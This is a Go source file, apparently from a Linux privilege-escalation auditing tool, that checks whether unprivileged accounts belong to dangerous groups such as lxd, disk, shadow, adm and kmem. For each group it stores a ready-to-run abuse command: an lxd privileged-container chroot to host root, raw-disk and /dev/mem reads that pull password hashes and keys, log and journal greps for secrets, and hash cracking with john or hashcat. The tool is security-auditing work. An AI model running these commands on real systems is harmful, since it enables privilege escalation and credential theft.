// Package groupprivesc implements check T-14: membership of a Unix group that
// hands an unprivileged account a privilege-escalation or sensitive-read path.
//
// Some stock groups are effectively a root grant (lxd/lxc let a member launch a
// privileged container that maps the host root; disk gives raw read/write of the
// block devices) while others leak secrets without full escalation (adm reads the
// restricted logs, shadow reads the password hashes, video reads the framebuffer).
// The full list is the risks table below (lxd, lxc, disk, adm, shadow, video,
// staff, kmem, ssl-cert, systemd-journal, libvirt, incus-admin, microk8s). For each
// risky group this reports the accounts that gain from it, with the exact command that
// abuses it. Groups whose power comes from a daemon (libvirt, incus-admin, microk8s)
// are reported only when that daemon is installed (see anyExists).
//
// Root-equivalent accounts are never reported (uid 0, or a member of an admin
// group such as sudo/wheel/admin), because they already hold root, so the
// group is not a *new* escalation for them. This keeps the stock first-user — who is
// usually in both sudo and groups like adm/video — out of the results.
//
// The docker group is deliberately not covered here: T-12 (pkg/docker) already
// reports it together with the daemon socket and userns-remap, which this check
// cannot see. Reporting it in both places would double-count.
package groupprivesc

import (
	"sort"

	"linumerator/checks/probe"
)

// expectedMembership lists vendor-default group memberships that ship on a stock
// install and are not a finding: a non-login system daemon the group's own purpose
// requires (e.g. the rsyslog account `syslog` must be in `adm` to read the logs it
// writes on Debian/Ubuntu; the `adm` account is in `adm` by default on RHEL-family).
// This mirrors T-04's expectedSetuid allowlist and keeps the check quiet on every
// stock host. Any account NOT listed here - a human user, or an unexpected account -
// in the same group is still reported, so a real misconfiguration (e.g. an app
// account added to `disk`) is never hidden.
//
// The name match alone never suppresses: isVendorDefault also requires the account
// to be non-login and in the system UID range (< 1000), so a real user who happens
// to be named like a daemon (e.g. a human `adm` with a login shell or a normal UID)
// is still reported.
var expectedMembership = map[string]map[string]bool{
	"adm": {"syslog": true, "adm": true},
}

// systemUIDMax is the exclusive upper bound of the reserved system-account UID
// range: accounts with UID < 1000 are vendor/daemon accounts, not human users.
const systemUIDMax = 1000

// isVendorDefault reports whether (user, group) is a known vendor-default membership
// that should not be flagged. All three must hold: the pair is allowlisted, the
// account cannot log in, and its UID is in the system range. If the account cannot
// be resolved it is treated as NOT a vendor default, so an unexpected entry is never
// silently suppressed.
func isVendorDefault(t probe.Target, group, user string) bool {
	if !expectedMembership[group][user] {
		return false
	}
	a, ok := t.AccountByName(user)
	return ok && !a.CanLogIn() && a.UID < systemUIDMax
}

// groupRisk describes one dangerous group: what a member gains, and how.
type groupRisk struct {
	name    string
	gains   string         // Finding.Gains: "root" for a true escalation, else what is exposed
	effect  string         // one clause: what membership buys
	command string         // the exact command that abuses it (one line; fuller steps in the doc)
	sev     probe.Severity // SevNone leaves the severity to the model (root code-exec)
	// confirm, when set, must return true for the escalation to hold on THIS host.
	// It gates groups whose risk depends on a resource state (e.g. staff needs
	// /usr/local group-writable) rather than membership alone. nil means
	// membership is sufficient (disk, shadow, ...).
	confirm func(t probe.Target, user string) bool
}

// risks is the catalogue of groups this check reports, in output order.
var risks = []groupRisk{
	{
		name:    "lxd",
		gains:   "root",
		effect:  "launch a privileged container that maps the host root filesystem, then chroot into it",
		command: "lxc image import alpine.tar.gz --alias a; lxc init a p -c security.privileged=true; lxc config device add p host disk source=/ path=/mnt/root recursive=true; lxc start p; lxc exec p -- chroot /mnt/root sh",
	},
	{
		name:    "lxc",
		gains:   "root",
		effect:  "launch a privileged container that maps the host root filesystem, then chroot into it",
		command: "lxc image import alpine.tar.gz --alias a; lxc init a p -c security.privileged=true; lxc config device add p host disk source=/ path=/mnt/root recursive=true; lxc start p; lxc exec p -- chroot /mnt/root sh",
	},
	{
		name:   "disk",
		gains:  "root",
		effect: "read and overwrite any file via raw block-device access (read /etc/shadow, plant root's SSH key)",
		// Filesystem-agnostic read: dd the raw root device and carve shadow-style
		// hash lines out of it. This works on ext, xfs and btrfs alike because it
		// reads the block device rather than parsing the filesystem - unlike debugfs,
		// which is ext-only and errors with "Bad magic number" on xfs/btrfs. No count
		// cap: the hashes can sit anywhere on the device (on xfs/LVM they are not in
		// the first 512 MB), and the tight regex - name, ':', a $id$, then a base64
		// char - rejects the random binary noise a loose pattern would match. The
		// write half is deliberately omitted: debugfs -w / raw writes to a mounted
		// device can corrupt it, and there is no safe one-liner for xfs/btrfs; the
		// write capability (what makes this Critical) is stated in `effect` instead.
		command: "dd if=$(findmnt -no SOURCE --nofsroot /) bs=4M 2>/dev/null | strings | grep -aE '^[a-z_][a-z0-9_-]*:\\$[0-9y]\\$[./A-Za-z0-9]' | head   # raw read, any filesystem. ext2/3/4 fast path: debugfs -R 'cat /etc/shadow' $(findmnt -no SOURCE --nofsroot /)",
	},
	{
		name:    "adm",
		gains:   "the contents of the restricted system logs",
		effect:  "read auth.log, syslog and other root-only logs, which routinely leak credentials and tokens",
		command: "grep -rIE 'pass(word)?=|secret|token|BEGIN (RSA|OPENSSH) PRIVATE KEY' /var/log 2>/dev/null",
		sev:     probe.SevMedium,
	},
	{
		name:    "shadow",
		gains:   "the password hashes in /etc/shadow",
		effect:  "read /etc/shadow and crack the hashes offline, then escalate with a recovered password",
		command: "cat /etc/shadow   # then: john --wordlist=/usr/share/wordlists/rockyou.txt hashes  (or hashcat -m 1800)",
		sev:     probe.SevMedium,
	},
	{
		name:    "video",
		gains:   "whatever is displayed on the console",
		effect:  "read the framebuffer and reconstruct the active session's screen (credential/secret disclosure)",
		command: "cat /dev/fb0 > /tmp/fb.raw   # dimensions in /sys/class/graphics/fb0/virtual_size; convert the raw RGBA dump to an image",
		sev:     probe.SevLow,
	},
	{
		name:    "staff",
		gains:   "root",
		effect:  "write to /usr/local/{bin,lib}: plant a binary or library that a root process later runs (Debian staff group)",
		command: "cp /tmp/payload /usr/local/bin/<name-root-runs>   # runs as root when a root cron/service/admin invokes it",
		// The staff escalation depends on /usr/local/{bin,lib,sbin} being group-staff
		// writable (historically root:staff 2775 on Debian). On current Debian these
		// are root:root 0755, so membership grants nothing - confirm before reporting.
		confirm: staffCanWriteUsrLocal,
	},
	{
		name:    "kmem",
		gains:   "the contents of kernel and physical memory",
		effect:  "read /dev/mem, /dev/kmem and /dev/port to extract credentials, keys and hashes straight from RAM",
		command: "dd if=/dev/mem bs=1M 2>/dev/null | strings | grep -iE 'password|BEGIN .*PRIVATE KEY'",
		sev:     probe.SevHigh,
	},
	{
		name:    "ssl-cert",
		gains:   "the server's private TLS keys",
		effect:  "read the private keys in /etc/ssl/private (impersonate the service, decrypt captured traffic)",
		command: "cat /etc/ssl/private/*.key",
		sev:     probe.SevMedium,
	},
	{
		name:    "systemd-journal",
		gains:   "the full systemd journal",
		effect:  "read every journald log, which routinely contains credentials, tokens and command lines",
		command: "journalctl | grep -iE 'pass(word)?=|secret|token'",
		sev:     probe.SevMedium,
	},
	{
		name:    "libvirt",
		gains:   "root",
		effect:  "control the system libvirt daemon, which runs as root and can attach host devices and paths to a VM",
		command: "virsh -c qemu:///system list --all   # confirm access; fix: gpasswd -d <user> libvirt",
		confirm: anyExists("/var/run/libvirt/libvirt-sock", "/run/libvirt/libvirt-sock", "/usr/sbin/libvirtd"),
	},
	{
		name:    "incus-admin",
		gains:   "root",
		effect:  "control the Incus daemon, which can run privileged containers with the host filesystem attached (same as lxd)",
		command: "incus list   # confirm access; fix: gpasswd -d <user> incus-admin",
		confirm: anyExists("/var/lib/incus/unix.socket", "/run/incus/unix.socket", "/usr/bin/incus"),
	},
	{
		name:    "microk8s",
		gains:   "root",
		effect:  "administer the local MicroK8s cluster, which can schedule privileged pods on this host",
		command: "microk8s kubectl get nodes   # confirm access; fix: gpasswd -d <user> microk8s",
		confirm: anyExists("/snap/bin/microk8s", "/var/snap/microk8s/current"),
	},
}

// anyExists returns a confirm function that holds when any of the given paths exists,
// i.e. the software the group controls is installed on this host. Groups whose power
// comes from a daemon are gated on this so a leftover empty group on a host without the
// software is not reported.
func anyExists(paths ...string) func(probe.Target, string) bool {
	return func(t probe.Target, _ string) bool {
		for _, p := range paths {
			if t.Exists(p) {
				return true
			}
		}
		return false
	}
}

// staffCanWriteUsrLocal reports whether the staff escalation actually holds: one of
// /usr/local/{bin,lib,sbin} is group-staff writable, so a staff member can plant a
// binary/library a root process later runs. On modern Debian (root:root 0755) this
// is false, so staff membership is not reported.
func staffCanWriteUsrLocal(t probe.Target, _ string) bool {
	for _, dir := range []string{"/usr/local/bin", "/usr/local/lib", "/usr/local/sbin"} {
		perm, err := t.Stat(dir)
		if err != nil || !perm.IsDir {
			continue
		}
		if perm.GroupWritable() && perm.Group == "staff" {
			return true
		}
	}
	return false
}

// Check reports accounts that gain from membership of a dangerous group.
func Check() (bool, string) { return scan(probe.System()) }

func scan(t probe.Target) (bool, string) {
	admins := t.AdminUsers()

	var findings []probe.Finding
	for _, r := range risks {
		for _, user := range t.UnprivilegedMembers(r.name) {
			if admins[user] {
				continue // already root-equivalent: the group is not a new escalation
			}
			if isVendorDefault(t, r.name, user) {
				continue // a vendor-default non-login system-daemon membership, not a finding
			}
			if r.confirm != nil && !r.confirm(t, user) {
				continue // the resource the escalation depends on is not present/writable here
			}
			findings = append(findings, probe.Finding{
				Path:     "/etc/group",
				Evidence: "account " + user + " is in the " + r.name + " group",
				Actor:    "user " + user,
				Gains:    r.gains,
				Effect:   r.effect,
				Command:  "remove " + user + " from the " + r.name + " group",
				Exploit:  r.command,
				// The precondition is the membership, not the mode of /etc/group, so
				// the default `namei -l /etc/group` would be misleading here.
				Confirm: "id " + user + "   # expect the " + r.name + " group in the list",
				Sev:     r.sev,
			})
		}
	}

	sort.Slice(findings, func(i, j int) bool { return findings[i].Evidence < findings[j].Evidence })
	return probe.Verdict(t.Report(findings))
}
